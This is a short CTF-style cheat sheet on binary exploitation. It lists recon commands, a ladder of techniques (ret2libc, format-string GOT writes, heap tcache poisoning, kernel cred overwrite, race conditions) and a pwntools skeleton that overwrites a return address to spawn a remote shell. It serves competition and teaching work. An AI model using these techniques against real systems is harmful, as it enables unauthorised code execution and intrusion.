# Binary Exploitation / Pwn

**When:** you have an ELF/PE + netcat host:port + "give me a shell"

## Recon (required before writing the exploit)

```bash
checksec --file=./pwn        # or rabin2 -I ./pwn
file ./pwn
python -c "from pwn import *; print(cyclic(200))"    # pattern
```

Know all of it: arch, PIE, NX, canary, RELRO, seccomp, buffer size, input function (`gets`/`read(n)`).

## Ladder

1. ret2win (no PIE, `win()`/`system("/bin/sh")` present) -> offset + `p64(win)`
2. ret2libc (NX on, PIE off) -> leak `puts@got` -> compute base -> `system`
3. format string (`%p` to find the offset -> `%n` to write GOT)
4. SROP / sigreturn (seccomp allows only `read/write/exit`)
5. heap: tcache poisoning, UAF, double free
6. kernel module / `/dev/xxx`: UAF, PCP spray, cred overwrite
7. TOCTOU / multi-session: two connections racing

## Rules

- wrong offset = crash without controlling EIP -> do not guess, use `cyclic_find`
- canary present -> must leak it first (format string / `puts` overread)
- seccomp enabled -> `ROPgadget --only 'syscall|ret'` + inspect allowed syscalls with `seccomp-tools`
- **Windows cannot run an ELF** -> analyze the header with Python, move dynamic work to WSL/Docker
- multi-stage chain (P1->P2->P3) -> write one end-to-end script; never patch it stage by stage
- every exploit longer than 1 line -> `exploit.py` (with `if __name__` + an argparse target)

## Standard exploit.py skeleton

```python
from pwn import *
context.binary = elf = ELF('./pwn')
context.log_level = 'info'
io = remote(sys.argv[1], int(sys.argv[2]))   # or process('./pwn')
OFFSET = cyclic_find(0x6161616c)
payload = flat({OFFSET: p64(elf.symbols['win'])})
io.sendline(payload)
io.interactive()
```

## Lessons

- [[references/lessons/2026-stdio-quals|references/lessons/2026-stdio-quals.md]] (TOCTOU multi-session, IP-pinned seccomp, kernel page-UAF, Windows chain)
